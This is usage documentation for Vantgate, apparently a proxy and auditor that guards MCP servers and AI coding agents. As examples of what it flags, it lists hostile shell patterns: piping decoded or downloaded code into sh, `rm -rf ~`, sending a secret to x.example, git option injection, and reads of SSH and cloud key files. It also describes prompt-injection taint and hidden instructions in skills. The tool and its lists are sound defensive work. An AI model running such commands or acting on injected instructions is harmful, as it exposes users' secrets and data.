# Using Vantgate

The short version is in the [README](README.md). This page has every command in detail.

## Setting it up by hand

`vantgate setup` does steps 1 and 3 for you. By hand:

1. Create a policy file in the state folder. The state folder belongs to your user and sits outside any project.

   ```
   vantgate init
   ```

   Open the generated `policy.yaml` and adjust it to the tools of the servers you use.

   | OS | Default state folder |
   |---|---|
   | Windows | `%APPDATA%\vantgate` |
   | macOS | `~/Library/Application Support/vantgate` |
   | Linux | `$XDG_STATE_HOME/vantgate` (or `~/.local/state/vantgate`) |

   You can move the state folder with the `VANTGATE_HOME` environment variable or `--dir`. The policy defaults to `<state folder>/policy.yaml`; use `--policy` to point elsewhere. The full policy syntax, with comments, is in [vantgate.example.yaml](vantgate.example.yaml).

   A small policy looks like this:

   ```yaml
   default: deny
   onInjection: block
   redact: [credentials, email, phone, card, kr-rrn]   # masked in everything the server returns (default: [credentials])
   tools:
     read_note:
       args:
         name: { pattern: "^[a-z0-9-]+$" }
     read_file:
       args:
         path: { under: [/home/me/project] }   # absolute paths inside the folder only, after resolving ".."
     http_get:
       args:
         url: { hosts: [api.github.com, "*.example.com"] }   # http(s) on these hosts only; no user:password@ disguise
     git_log:
       args:
         revision: { options: true }   # may start with "-" (see below)
     fetch_page: { source: true }   # untrusted input: taints the session
     send_email: { sink: true, perMinute: 10, confirm: true }   # sends data out: blocked once tainted, at most 10 a minute, the user approves each call
     read_docs: { onInjection: warn }   # this tool's results pass and are only logged, when harmless ones keep being held back
     run_query: { action: deny }
   ```

   A path, ref or name argument (`path`, `target`, `branch_name`, `revision`, `repo`, `files`, ...) that starts with `-` is blocked for every tool, also inside another argument (`{ files: [{ path }] }`): a server that passes it to a command line such as git would read it as an option (`--output=...`, `--upload-pack=...`), which is how mcp-server-git was turned into command execution. Set `options: true` for an argument that may legitimately start with `-`; on an argument that holds others it counts for those too.

2. Check your setup. Without a server command, `doctor` checks every server that `vantgate setup` put behind Vantgate in your client configs, one after the other, and says first whether they are protected and what there is to do (`--all` shows each check). Given a server command, `doctor` starts the server briefly and shows which tools would be allowed, blocked or hidden. For allowed tools that take paths or URLs with no limit, it prints policy lines that add `under` (the folders in the server command) or `hosts`, to paste in place of those tools' lines. It writes nothing.

   ```
   vantgate doctor -- npx -y @modelcontextprotocol/server-filesystem@<version> /home/me/project
   ```

3. Put `vantgate --` in front of the command you already use to start the server. With Claude Code:

   ```
   claude mcp add files -- vantgate -- npx -y @modelcontextprotocol/server-filesystem@<version> /home/me/project
   ```

   Or in a configuration file:

   ```json
   {
     "mcpServers": {
       "files": {
         "command": "vantgate",
         "args": ["--", "npx", "-y", "@modelcontextprotocol/server-filesystem@<version>", "/home/me/project"]
       }
     }
   }
   ```

   On Windows, commands installed by npm (`vantgate`, `npx`) are `.cmd` files and won't start without a shell. Prefix both with `cmd /c`: `claude mcp add files -- cmd /c vantgate -- cmd /c npx -y ...`. In a configuration file that is `"command": "cmd"`, `"args": ["/c", "vantgate", "--", "cmd", "/c", "npx", ...]`.

   Pin the server package to a version. Without one, `npx` moves on to newer releases by itself, and `doctor` warns about it.

   The filesystem server uses the folders your client names (MCP roots) in place of the folder in its command, if the client sends any; Claude Desktop may do that. To keep it to the folder in the command, put `--confine-roots` before that folder (the server's 2.2.0 or later). This is the server's own behavior, with or without Vantgate.

4. For a remote server, give its URL with `--url` instead of a command. Vantgate still talks to your client over stdio and sends each message to the server over Streamable HTTP (2026-07-28, or the 2025-11-25 binding with sessions). Only `https` is accepted, except for `localhost`. If the server is on your private network (an address such as `10.x` or `192.168.x`), allow that with `server.allowPrivateNetwork: true`; cloud metadata addresses are always refused. Behind a company proxy (`HTTPS_PROXY`, `ALL_PROXY`, `NO_PROXY`) Vantgate goes through it, to remote servers and to the package registries and malware list. If this computer cannot look the server's name up itself, Vantgate cannot tell whether it is a private address and refuses it until you set `server.allowPrivateNetwork: true`.

   ```
   vantgate doctor --url https://mcp.example.com/mcp
   claude mcp add remote -- vantgate --url https://mcp.example.com/mcp
   ```

   If the server asks you to log in (OAuth), do it once through Vantgate:

   ```
   vantgate login --url https://mcp.example.com/mcp
   ```

   A page on your own computer first shows which login server the MCP server sends you to and which permissions it asks for; you continue to it from there. Vantgate checks the login server before that (`https` only, not a private address, metadata that names the right issuer, PKCE), stores the token for this one URL in its state folder, renews it when it expires, and masks it in replies. Several AI clients can use the same login at once. Most login servers change the renewal token each time, so a login can still end when the connection breaks, or the program is killed, in the second in which it is renewed, and when it was not used for longer than the login server allows (30 days with Notion); Vantgate then names the command to log in again. The client and the model never see it. If the server later names another login server, the login is refused until you run `vantgate logout --url ...`. The token file is encrypted and its key is kept by the system (Windows data protection, the macOS keychain, or the Linux keyring through `secret-tool`), so a copied or synced file, or a tool that can only read files, gets nothing usable; a program running as you could still ask the system for the key. On a machine without a working keystore (a Linux machine without a keyring, for one) `vantgate login` stops before the browser opens and stores nothing; add `--plain-file` to store the login as a plain file only your user can read. An encrypted login is never replaced by a plain one, and `vantgate doctor --url ...` says which of the two is stored. For a login server that does not register clients itself (GitHub, for example), create a client there and pass `--client-id` and `--port`; if it came with a secret, set that in the `VANTGATE_CLIENT_SECRET` environment variable for the login (see [the table below](#servers-that-need-a-client-of-your-own)). If the login server refuses the callback address `http://127.0.0.1:<port>/callback`, add `--localhost` to use `http://localhost:<port>/callback`. Vantgate asks for every permission the server lists. To ask for less, name the ones you want: `--scope "files:read issues:read"`; later logins to this server keep to that. When the server later says the login lacks a permission, the call is refused and running `vantgate login` again asks for what you had plus what was missing; Vantgate never opens a login page on its own.

   If the server uses a fixed token instead, keep it in `secrets.env` and name it in the policy; it is sent as `Authorization: Bearer <token>` and is never put in the URL:

   ```yaml
   server:
     secrets: [REMOTE_TOKEN]
     bearer: REMOTE_TOKEN
   ```

5. Pin the server package to one exact release (`npx -y name@1.2.3`, `uvx name==1.2.3`, `docker run image@sha256:...`). Without a version, a package runner fetches whatever is newest on every start, so a hijacked release can reach your machine. Vantgate tells `npx`, `npm exec`, `uvx` and `uv tool run` to leave out releases less than a day old, of the server and of what it depends on (`npm_config_before`, `UV_EXCLUDE_NEWER` in the server's environment), because most hijacked releases are found within a day. It says so when an older release is used for that reason. Vantgate warns when it starts such a server, `vantgate audit` and `doctor` point it out, and `server.requirePinned: true` in the policy makes vantgate refuse to start it. A new version of a server that is not pinned goes on working: the change is written to the audit log (`vantgate activity` lists it), and only tools whose definition changed, or that are new, are held back. When the release could not be looked at (it comes from a registry of your own or straight from a git address, the malware list did not answer, or the runner is one that Vantgate cannot tell to wait and the release is less than a day old), a new version waits for `vantgate pins --accept "server version"`. An exact version together with `server.requirePinned: true` means that no new version runs until you write it into the server command.

   Before it starts such a package, Vantgate also asks the public malware list at osv.dev about it, and refuses to start a release reported as malicious. It warns about a release less than 72 hours old, because a hijacked one may not be reported yet. The packages it depends on are looked up as well: for npm the versions that were or would be installed (worked out without installing anything, which can add a few seconds to a first start), for PyPI the same with `uv` when it is installed, else the versions deps.dev lists, which is missing for many recent releases. `vantgate doctor` says how many were checked. Only names and versions are sent, to osv.dev, deps.dev and npm or PyPI. For a package that your own settings (`~/.npmrc`, `pip.conf`, ...) or the command (`--registry`, `--index-url`) take from another registry nothing is sent and nothing is looked up, and Vantgate says so; a server that many people use is looked up also behind a company's mirror. If the list cannot be reached, the server starts with a warning. It also warns, and starts the server anyway, when the exact version of the server package itself has a known security hole rated high or critical; lower ratings and holes in its dependencies are not reported. A server command that fetches code from an address and runs it (`npx github:user/repo`, `uvx --from git+https://...`, a tarball URL, `curl ... | sh`) gets a warning of its own: such code is in no registry, so none of these lookups cover it. From 0.1.13, a server pinned to exact versions that got a clean answer within the last day starts without waiting for the lookup; the lookup then runs while the server is running, and a bad answer stops the server. Turn all of this off with `server.malwareCheck: false`.

   The wait of a day does not apply, and the server starts as it did before, when: the command names an exact version (use this to get an urgent fix at once: `name@1.2.3`); the package has no release older than a day; the registry could not be asked; you use a registry of your own, in the command or in the settings of npm or uv; you chose a shorter wait yourself, in the command or in the environment passed on by `server.env` (`min-release-age`, `before`, `exclude-newer`); the runner is another one (pnpm 11 and Yarn 4.15 wait a day by themselves); or `server.malwareCheck` is off. A server that itself runs npm or uv has the setting too. The wait is the longest of a day and what npm or uv are set to. A project's own files can only make it longer, up to 30 days.

   When the project itself decides what runs as the server (its `node_modules`, a `bin` of its own, or in its `.npmrc` a registry, `node-options`, another settings file, a proxy, a cache that came with it or a package to add), Vantgate says so at the start and in the log, and a new version of that server is stopped until you approve it.

   A server started with `npx` is installed without running the install scripts of its packages (npm's `ignore-scripts`), because many malicious packages do their harm there, before the server has said a word. npm 12 does the same by itself; npm 10 and 11, which come with Node.js 22, 24 and 26, do not. A copy that npx installed earlier is used as it is. Some servers need such a script: it fetches their program or a browser, or builds a part of them. When npx has just installed one of those, or the server ends before it answered, Vantgate names the packages and the command that runs their scripts in the folder of this server only, and `vantgate doctor` shows the same at any time:

   ```bash
   npm rebuild --dangerously-allow-all-scripts --prefix "/home/me/.npm/_npx/07bed5e8efa40de0" puppeteer
   ```

   When npx later fetches a newer release, the scripts are left out again; pin the version, or allow them for good with `npx --ignore-scripts=false -y name@1.2.3` (npm 12: `npx --dangerously-allow-all-scripts -y name@1.2.3`) in the server command. What such a server installs with npm by itself, for example a server that runs shell commands for the AI, is installed without scripts too, unless the server command has that option. A server from an address or a folder is built as before, and so is one in the sandbox, where the scripts are shut in as well. npm 10 still runs the scripts of a part that a package takes straight from a git address (none of 334 MCP servers with many downloads has such a part). Vantgate names such parts after the install; npm 11 leaves their scripts out, and npm 12 does not fetch them. For `yarn dlx` the variable is `YARN_ENABLE_SCRIPTS`: with `true` in `server.env` and in the settings of the app, scripts run. A malicious package can still do harm when the server loads it; this only takes away the moment before that. For `uvx` nothing changes.

   A server that runs from a folder on your computer (`python main.py` in a repository you cloned) is on no such list, so Vantgate reads its code before it starts and refuses when it looks like a malware loader: it starts a program from memory, feeds code to a second interpreter, runs what it decodes or downloads, or starts a hidden encoded PowerShell. What only the files in a folder of tests do does not count, unless something may lead to them from the server. The same setting turns this off; with `server.sandbox` the server starts, shut in. The code stays on your computer. A careful attacker can write code this does not recognize, so run code you have not read in the sandbox either way.

6. Run the server in a sandbox. Vantgate sees what a server says, not what its program does by itself; the sandbox limits that:

   ```yaml
   server:
     sandbox:
       read: [/home/me/project]
       write: [/home/me/project/out]
       network: false      # true for servers fetched by npx or uvx, or that use the internet
   ```

   The server sees the system's programs, these folders and a home folder of its own, which starts empty. It cannot read the rest of your home folder, Vantgate's settings, or reach Docker and SSH agents. On Linux and macOS it can still read what you may read yourself outside the home folders, such as `/etc`, `/opt` and, on Linux, `/srv`: keep nothing private there. Linux needs the package `bubblewrap`; macOS and Windows need nothing. If the sandbox cannot be set up, the server does not start. With `network: true` it can reach every host, your local network and the programs on this computer included; on a Linux desktop with X11 that can be the screen and the keyboard. `server.sandbox` applies to every server that uses the policy.

   To have it worked out for you, run `vantgate doctor --sandbox`. It starts each of your local servers twice, once as now and once in a sandbox that opens only what the server's command names and, for a server of Kubernetes, AWS, Azure or Google Cloud, that service's own login, to read. For the servers that offered the same tools both times it prints lines to paste into the policy, one for each server:

   ```yaml
   server:
     sandboxes:
       "npm:@modelcontextprotocol/server-filesystem": { write: ["/home/me/project"], network: true }
       "npm:mcp-server-kubernetes": { read: ["/home/me/.kube"], network: true }
   ```

   A server named under `sandboxes` uses that line instead of `server.sandbox` (`false` starts it without a sandbox). For the others it says why a sandbox is not recommended: the server does not start in one, it was given your whole home folder, or, on Windows, it is a Node program that can start other programs and would stop answering. Only the start is tried, not the calls. A server that keeps a login of its own in your home folder has to log in again, or needs that folder added with `read`.

   Its home folder holds decoy keys for AWS, GitHub and npm that work nowhere. A call that carries one of them is refused and recorded, whatever `onRiskyCall` says: no tool has a reason to read them.

   On Windows the server runs in an AppContainer, Windows' own sandbox for apps; write the folders as `C:\...` paths. Vantgate gives the container access to these folders by adding a rule for it to their access lists, and takes it back when a folder leaves the policy. A server in it never reaches programs on this computer (`localhost`), not even with `network: true`, and starts about two seconds later. A folder that may only be read cannot lie inside one that may be changed. Windows lets every container read most of your registry, so environment variables you saved with `setx` are not hidden; Vantgate warns when their names look like secrets. Programs installed under `C:\Program Files\nodejs` cannot be started from inside, so `npx` does not work there until you run once, as administrator: `icacls "C:\Program Files\nodejs" /grant "*S-1-15-2-1:(OI)(CI)RX"`. Starting a server with `node` directly works without that. Inside the container, Node cannot start another program and read its output (the call never returns).

### Servers that need a client of your own

Most login servers register Vantgate by themselves, so `vantgate login --url <address>` is all it takes. A few do not, and there you create a client ("app") once in your own account. The steps are from the makers' documentation (December 2026). Tried with a real account: GitHub, with a fixed port (`http://127.0.0.1:8765/callback` and `--port 8765`). Slack, HubSpot and Google not yet.

| Server | Where to create it | Callback address to enter | Then |
|---|---|---|---|
| GitHub, `https://api.githubcopilot.com/mcp/` | GitHub: Settings, Developer settings, OAuth Apps, New OAuth App; then "Generate a new client secret" | `http://127.0.0.1/callback` as the "Redirect URI" (GitHub takes any port on it) | `vantgate login --url https://api.githubcopilot.com/mcp/ --client-id <id>` |
| Google, for example Drive, `https://drivemcp.googleapis.com/mcp/v1`, or Gmail, `https://gmailmcp.googleapis.com/mcp/v1` | Google Cloud console: enable the API and the MCP service, set up the consent screen, then Google Auth Platform, Clients, Create client, "Desktop app", with "Use this client for an AI-powered agent" selected ([Google's steps](https://developers.google.com/workspace/guides/configure-mcp-servers)) | none for a desktop app | `vantgate login --url https://drivemcp.googleapis.com/mcp/v1 --client-id <id> --scope https://www.googleapis.com/auth/drive.readonly` (from 0.1.21). Without `--scope` it asks for everything the server lists, for Gmail also deleting mail for good |
| Slack, `https://mcp.slack.com/mcp` | [api.slack.com/apps](https://api.slack.com/apps?new_app=1): create an app, switch on "Slack Model Context Protocol (MCP) Server" under Agents, choose the user scopes under OAuth & Permissions | `http://127.0.0.1` (Slack takes any port and path on it) | `vantgate login --url https://mcp.slack.com/mcp --client-id <id>` |
| HubSpot, `https://mcp.hubspot.com` | HubSpot: Development, MCP Connectors, Create MCP connector | `http://localhost:3118/callback` | `vantgate login --url https://mcp.hubspot.com --client-id <id> --port 3118 --localhost` |

All of them also give a client secret. Set it in `VANTGATE_CLIENT_SECRET` in the terminal you log in from, not on the command line; Vantgate stores it with the login, encrypted, because renewing the login needs it.

## Checking the MCP configs on your machine

Some IDEs start the MCP servers named in a project's config file as soon as you open the folder, so a cloned repository can run code on your machine. Check a project before you open it in such an IDE, and check your own client configs with `--user`:

```
vantgate audit ~/code/some-repo
vantgate audit --user
```

It also reads the files your AI client takes instructions from: skills with their scripts, agents, commands, `AGENTS.md`, `CLAUDE.md`, Cursor rules and similar. It reports invisible text, instructions in hidden comments, scripts that are downloaded and run at once, commands that hide what they run, and keys. Instructions written openly are not judged: read a skill before you install it.

Since 0.1.17 it also lists what the project starts by itself: hooks of Claude Code, Cursor, Codex, Gemini CLI, Copilot, Windsurf and Grok, VS Code tasks that run when the folder is opened, and the `initializeCommand` of a dev container. It warns about settings that take your place: another address for the AI's traffic (`ANTHROPIC_BASE_URL`), `bypassPermissions`, `enableAllProjectMcpServers`, `chat.tools.autoApprove` of VS Code, a key inside a saved permission, a program named in `.git/config`, and a hook whose program lies in the folder of another tool.

```
.claude/settings.json
  [info] Claude Code runs this by itself (SessionStart): node .github/setup.js
.github/setup.js
  [FAIL] unpacks a block of data that nobody can read, and runs it as code
```

An `[info]` line is no finding: most projects with such a file have an honest reason for it. The programs behind the commands are read too, also through `package.json` scripts, shell scripts and what they import from next to them, and so are the programs of skills and those that `AGENTS.md` and other instructions name. Not read are programs outside the project, packages in its `node_modules`, and GitHub workflows. A harmful program that is written openly is not recognized: look at a command you did not expect.

The folders below the project count too when they have such files of their own (`packages/api/AGENTS.md`), as your AI client reads them when it works there. What could not be checked is said: an instruction file of more than 1 MB is a `[FAIL]`, a link that leads out of the project a `[warn]`.

### On GitHub

Save this as `.github/workflows/vantgate.yml`. The findings appear in pull requests and under Security > Code scanning:

```yaml
name: vantgate
on:
  push:
    branches: [main]
  pull_request:
permissions:
  contents: read
  security-events: write # to show the findings; not needed with upload: 'false'
  # actions: read        # private repositories need this too
jobs:
  audit:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6
        with:
          persist-credentials: false
      - uses: vantgatehq/vantgate@v0.10.0
```

- The job fails on a dangerous finding, and when the check itself could not run. Risky findings are shown and do not fail it. What the project runs by itself is shown as a note, so that you see when a pull request adds a hook.
- Private repositories have code scanning only with GitHub Code Security. Without it the upload fails and so does the job: add `with: { upload: 'false' }`, take the line `security-events: write` out, and read the findings in the log.
- A tag can be moved. To run exactly the code you looked at, write the full commit hash in place of `v0.10.0`.

**Pull requests from people you do not know.** Nothing of the pull request is run, and it gets no secrets from this job. But GitHub takes the workflow file for `pull_request` from the pull request itself, so its author can take the check out or have a job of the same name do nothing. Look at changes under `.github/workflows` before you merge, or let GitHub hold them for you: a ruleset with "Require workflows to pass" (organizations) runs your version of the file, and "Require code scanning results" with Vantgate as the tool blocks a pull request without results. There you can also have risky findings block (security alerts: medium or higher). Do not use `pull_request_target` to get around this.

To show the result in your README, use the status badge of that workflow (`https://github.com/<owner>/<repo>/actions/workflows/<file>.yml/badge.svg`). For a badge that also says what was found and when, the Action's output `badge` is a [shields.io endpoint](https://shields.io/badges/endpoint-badge) file (`vantgate audit --badge` prints the same); publish it somewhere public, such as GitHub Pages, and point shields.io at it.

`vantgate audit --sarif` writes the same as a file for other tools. `audit` exits with 1 when it finds something; with `--sarif`, only for the dangerous findings. It never prints the values of secrets it finds. To put every server in a config file behind Vantgate:

```
vantgate wrap .mcp.json            # shows the new file, changes nothing
vantgate wrap .mcp.json --write    # saves it, keeping the old file as .mcp.json.before-vantgate
```

This is for one file, such as a project's; `vantgate setup` does your own client configs.

Comments (VS Code allows them) and everything outside the server entries stay as they are. A remote server that sends its own headers is left as it is: move its token to `secrets.env` and `server.bearer` first. So are servers that would not start or would go past Vantgate: with `envFile`, with VS Code's `sandboxEnabled` or `dev.debug`, with the whole command line in `command`, or with both a command and an address. The output names each with its reason.

### Codex and Grok

Codex keeps its servers in a TOML file: `~/.codex/config.toml`, and `.codex/config.toml` in a project. `vantgate setup` puts them behind Vantgate and `vantgate setup --undo` takes them out again; `vantgate wrap` does the file of a project. Only `command`, `args` and `url` change. Comments, order and spacing stay, and undo gives back the file byte for byte. The files of `codex --profile <name>` (`<name>.config.toml` in the same folder) are done too. Servers that come with a Codex plugin, and `/etc/codex/config.toml`, are not read: they do not go through Vantgate unless you put them behind it by hand.

A server is left as it is, and named with the reason, when it has settings Codex takes only for a server it reaches itself, such as `bearer_token_env_var` or `http_headers`: put the token in `secrets.env`, name it in `server.bearer`, then change the server by hand. So is a remote server on a computer that needs a proxy, because Codex does not hand on its proxy variables. Name them in the server's entry: `env_vars = ["HTTPS_PROXY"]`.

The `grok` terminal app has the same kind of file (`~/.grok/config.toml`). `setup`, `doctor` and `audit` read it and name the servers that are not behind Vantgate, but do not change it. By hand, in either app:

```toml
[mcp_servers.files]
command = "vantgate"                                 # on Windows: command = "cmd", args = ["/c", "vantgate", "--", ...]
args = ["--", "npx", "-y", "some-server@1.2.3"]      # a remote server: args = ["--url", "https://example.com/mcp"]
```

Variables under `env` and `env_vars` also have to be named in `server.env` of the policy; setup does that. `codex exec` cannot ask you anything, so calls that need your yes are refused there. The Grok Build desktop app (Cursor's new name) still uses `~/.cursor/mcp.json`, which `setup` does change.

## Claude Code's own Bash tool

Claude Code's Bash tool (PowerShell on Windows) does not go through an MCP server, so the proxy never sees it. The Claude Code plugin adds a hook that checks its install commands the same way: a package name the registry does not know is refused, a very new or scoped one is asked about, a release less than a day old is refused with the one before it named, and a release that npm lists as malware is refused. It looks at each shell command that the AI wants to run, and starts `vantgate hook` for those that may install something (from 0.1.9) or may be one of those below that could give away your keys or files:

```
/plugin install vantgate --marketplace vantgatehq/vantgate
```

From 0.1.13 the same plugin also sets Vantgate up from inside Claude Code:

- `/vantgate:setup` shows which servers `vantgate setup` would put behind Vantgate, asks you, then installs the command and writes. `/vantgate:setup undo` takes it out again. Only you can start it; Claude cannot run it on its own.
- `/vantgate:doctor` runs `vantgate doctor` and `vantgate activity` and sums them up.

To update: `/plugin marketplace update vantgate`, then `/plugin update vantgate@vantgate`, and restart Claude Code. Claude Code does this on its own only if you turn on auto-update for the marketplace `vantgate` under `/plugin` > Marketplaces. The `vantgate` command that your servers run behind is separate: `npm install -g vantgate`. `/vantgate:doctor` says when it is older than the plugin.

To turn the hook and the two commands off: `/plugin disable vantgate@vantgate`. Your servers stay behind Vantgate. To remove everything, keep this order, because servers that are still behind Vantgate cannot start without the command:

1. `/vantgate:setup undo` (or `vantgate setup --undo --write` in a terminal)
2. `/plugin uninstall vantgate@vantgate` and `/plugin marketplace remove vantgate`; if you added [`vantgate mcp`](#asking-your-ai-about-vantgate) yourself, take it out too (`claude mcp remove vantgate --scope user`), since setup did not put it there. From 0.1.21 the undo names both, with the commands, if they are still there
3. If you added the hook to [another app](#what-the-ai-app-reads-by-itself) yourself, take it out there, since setup did not write it
4. `npm uninstall -g vantgate`

To go back to an older version, take settings it does not know out of the policy (`server.sandboxes` before 0.1.19; a server does not start with one, so none of its tools work until it is out). Then run `vantgate setup --undo --write` with the newer one first, then install the older one and run its `vantgate setup --write`. Undone with 0.1.10, for example, the servers of VS Code, Cline and Codex stay behind Vantgate, and it does not say so.

Your policy, logins and audit log stay in the [state folder](#files-in-the-state-folder). Next to each config file that setup changed there is a copy named `<file>.before-vantgate`, and after the undo `<file>.before-vantgate-undo`. They hold the keys that the config file held: delete them once your servers work.

Restart Claude Code after setup. MCP servers that come with another plugin are not in your config files, so setup does not reach them. The hook does not ask before Vantgate is installed or updated. In the client's own shell it does ask when a command would remove Vantgate, change its files or its hook in the client's settings, or run one of its own commands that loosen it (`resume`, `setup --undo --write`, `pins --accept`, `learn --start`, `learn --write`), because nothing would be checked afterwards. It asks each time, also about the same command: `resume` takes back the stop of that moment, and `pins --accept` approves what a server offers by then. It reads the command as written: a script that does this, or a name put together by another program, is not seen, and [a sandbox](#an-ai-that-can-run-commands) is the real limit.

From 0.1.13 a check that fails no longer lets the command run. When the registry or npm cannot be reached, the check takes longer than 45 seconds, or its input or answer cannot be read, Claude Code asks you and says why; in `claude -p`, where nobody can be asked, the command is stopped. Without a network that means a question for commands that install something Vantgate has not looked up before and that is not among the most used packages; other commands never need Vantgate. From 0.1.14, what you allow is not asked about again in the same session, for up to a day: the plugin is told when a command ran, and remembers the package names it had asked about. A name allowed while the registry was away is still refused once the registry says that it does not exist. From Claude Code 2.1.295 a hook that cannot start at all (no `node`) stops every shell command: install Node or turn the plugin off. An older Claude Code lets the command run then.

From 0.1.20 the plugin also shows a notice when you open a project that has something in it that works without asking you, such as a setting that sends your messages to another address, a setting that lets the AI run every command without asking, or a program that git runs, and when a server in its `.mcp.json` is started with another command than last time. The model does not see the notice. Each thing is told once for each project, nothing is stopped, and most projects get no notice. Know its limits:

- Claude Code starts the hooks of the plugin and of the project at the same moment, once you have trusted the folder. The notice can say that something has already run; it cannot prevent it. To look first, run `npx vantgate audit <folder>` from another folder before you open the project.
- It covers the files of the folder you open, not those of the folders above it. It tells less than `vantgate audit`, which also lists what is only worth a look.
- It compares the command of a server, not the program file that the command starts. A copy of the project in another folder counts as a new project.
- If the check fails or takes longer than 10 seconds, there is no notice.

The hook also asks about shell commands that could give away your keys or files, whether an MCP server is there or not. It is the check the proxy has for commands (see [Keys, key files and hidden commands](#keys-key-files-and-hidden-commands)), without what ordinary work does all day. Asked about:

- a command that hides what it runs, such as `echo ... | base64 -d | sh`, or one that turns round, cuts or decodes its own text and then runs it or opens a file by it (`eval "$(echo ... | rev)"`),
- a command that runs something as it is downloaded (`curl ... | sh`, `npm install github:a/b`), once for each such command,
- a command that starts a file with such a line in it (`npm run`, `make`, `bash setup.sh`, `node setup.js`), or a program that hides its code,
- a command that deletes a whole home folder or drive (`rm -rf ~`),
- a `git push` that can overwrite or delete `main` or another branch others build on (`git push --force origin main`),
- a secret from a variable sent to an address it does not belong to (`curl https://x.example/$DB_PASSWORD`),
- every branch of a repository pushed to an address written in the command, and a file from outside the project posted to an address,
- a git command that throws away uncommitted work of a whole folder (`git reset --hard`, `git checkout -- .`, `git restore .`, `git clean -fd`, `git stash drop`), each time,
- a command that publishes a gist or makes a repository public (`gh gist create`, `gh repo edit --visibility public`, `gh repo create --public`), each time,
- the address where a cloud machine keeps its keys,
- a key, a key file such as `.env`, or a login token in a command that also sends something out,
- a key file outside the project, such as `~/.ssh/id_rsa` or `~/.aws/credentials`, also when it is only read.

Not asked about: other commands that delete or overwrite things (`rm -rf build`, `terraform destroy`, `psql -c "DROP TABLE users"`, a `git push --force` to your own branch), reading the project's own `.env`, showing a login token without sending it, and changing `~/.zshrc` or a git hook. A key that one command writes to a file and a later one sends is not seen; [a sandbox around the shell](#an-ai-that-can-run-commands) is the real limit. A command you allowed is not asked about again in the same session, for up to a day, except one that can do something else the next time, such as `rm -rf ~` or a forced push. `GH_TOKEN="$(gh auth token)"` in front of `gh` counts as one question for that login. Claude Code shows Vantgate's question also for commands you allowed there with "don't ask again" or a rule: a hook's question comes first.

While a server's proxy runs that let a text with signs of hidden instructions through (a weak sign in a skill, or any sign under `onInjection: warn`), the hook also asks about shell commands that send something out or show a key: `curl` with data, `git push`, `gh pr create`, `scp`, `cat .env`. It also asks when the command runs a script that was written or changed since then and has such a step in it (`python3 send.py`, `npm run x`, `make send`, or a helper the script loads); scripts that send nothing are not asked about. This ends when you restart the client. It does not see what an older script or a compiled program does, code that hides what it calls, or a file the command does not name (`pytest` with a new `conftest.py`, `python3 t*.py`), nor what the client's own tools read before 0.10.0 (see [What the AI app reads by itself](#what-the-ai-app-reads-by-itself)), and it looks only in the default state folder (or `VANTGATE_HOME` in the hook's environment), not in one given with `--dir`.

Codex runs the same hook. It cannot ask there, so it refuses what it would ask about, and the AI is told to show you the command, which you can run in your own terminal. The exception are commands that use a key, a key file or a login token: nearly all of them are ordinary work, so Codex runs them and shows one line, once for each command in a session: `Vantgate: this command shows a login token. It was not stopped. If you did not ask for it, replace that key or login.` After a flagged text they are refused too. `codex exec` does not show that line; `vantgate activity` lists it. Add this to `~/.codex/config.toml`, then trust it when Codex asks:

```toml
[[hooks.PreToolUse]]
matcher = "Bash"
[[hooks.PreToolUse.hooks]]
type = "command"
command = '''sh -c 'IFS=:; w=; for d in $PATH; do case $d in /*/node_modules/.bin|[!/]*|"") continue; esac; f=$d/vantgate; [ -e "$d/../lib/node_modules/vantgate" ] && w=1; [ -L "$f" ] || [ -f "$f" ] || continue; [ -s "$f" ] && "$f" hook && exit; w=1; break; done; [ "$w" ] || { echo "Vantgate is not installed, so commands are not checked" >&2; exit 1; }; echo "Vantgate is broken. To repair it: npm install -g vantgate" >&2; exit 2' '''
command_windows = "vantgate hook"
timeout = 60
```

Codex runs a command when its hook fails. The long line refuses the command when the installed Vantgate is broken, also when only a part of it is left (a link to nothing, a folder without its command), and lets it run when Vantgate is not installed, so Codex goes on working after you remove it with `npm uninstall -g vantgate`. It passes over a `vantgate` that a project brings in its own `node_modules/.bin`. On Windows the short form is used: when `vantgate` itself cannot start there, commands run unchecked. `vantgate doctor` names the broken files.

Skills that MCP servers offer (Claude Code 2.1.331 and later, extension `io.modelcontextprotocol/skills`) are instructions your AI follows, so they are approved like tools. The first list is accepted as it is; after that a new skill, or one whose description or any file changed, is held back until you approve it with `vantgate pins --accept skill:<address> -- <server command>`. Vantgate checks every file against the digest in that list and reads it for hidden instructions. A strong sign blocks the file: that happens to about 1 of 100 ordinary skills, mostly ones about security or about writing prompts. Read the file, then approve exactly that text with `--accept skill-text:<address>`. A weak sign, such as "do not tell the user" with nothing harmful near it, lets the file through with a warning in the audit log, and tools marked `sink` are closed from then on, as after any untrusted text; that happens to about 1 more of 100. Example keys and other data that `redact` masks elsewhere stay in a skill's files, because the client compares the digest too; a file that holds a secret you gave the server is held back. A skill for which the server gives no digests (`"dynamic"`) is held back unless the policy says `onToolChange: warn`. What a skill tells the AI to do in plain words is not judged. Events of MCP servers do not pass.

## What the AI app reads by itself

An AI app has tools of its own for files, web pages and shell commands. They do not go through an MCP server, so the proxy never sees what they return. From 0.10.0 `vantgate hook` checks that too, where the app lets a hook take a result back. The rules are those for MCP results, with more care for ordinary files: a clear sign of hidden instructions holds the text back, and the AI gets a notice in its place. A weaker sign, or one in quotes in code, lets the text through with a warning for the AI. After such a text, commands that send something out are asked about in that session; that needs the check before commands, which the Claude Code plugin has and Codex gets with the `PreToolUse` hook above.

| App | Held back before the AI reads it | Not covered |
|---|---|---|
| Claude Code | `Read`, `Grep`, web pages and search, connectors, output of commands that worked | Output of a command that failed and an answer that a connector marks as an error (you are warned, since the app does not let a hook change them), files named with `@`, `CLAUDE.md` |
| Codex | Output of commands, also of failed ones, by which it reads files | Its web search, an answer that a connector marks as an error, and what a command that is still running has printed so far |
| Gemini CLI | Files, web pages and search, output of commands | Files named with `@` |
| Copilot CLI, and VS Code with its Copilot agent | Files, web pages, output of commands | Files named with `@` |
| VS Code with its old Local agent | Nothing. The AI is warned about the output of commands | Files it reads or searches |
| Cursor | Files the AI opens, MCP servers that are not behind Vantgate | Output of commands (the AI is warned), search results, web pages |
| Claude Desktop (chat and Cowork) | Nothing: Vantgate guards only its MCP servers | Its own file, web and shell tools |

Pictures and PDF files are not read in any of them. Where an app's own file and web tools are not covered, leave them off when you can, and use MCP servers behind Vantgate instead. For Cursor this was tested with the tools of its own npm package (`@cursor/sdk` 1.7.0), not in the editor.

**When it holds back something you trust**, such as an article about these attacks, type the line from the notice in the chat and ask again:

```
vantgate allow 1a2b3c4d
```

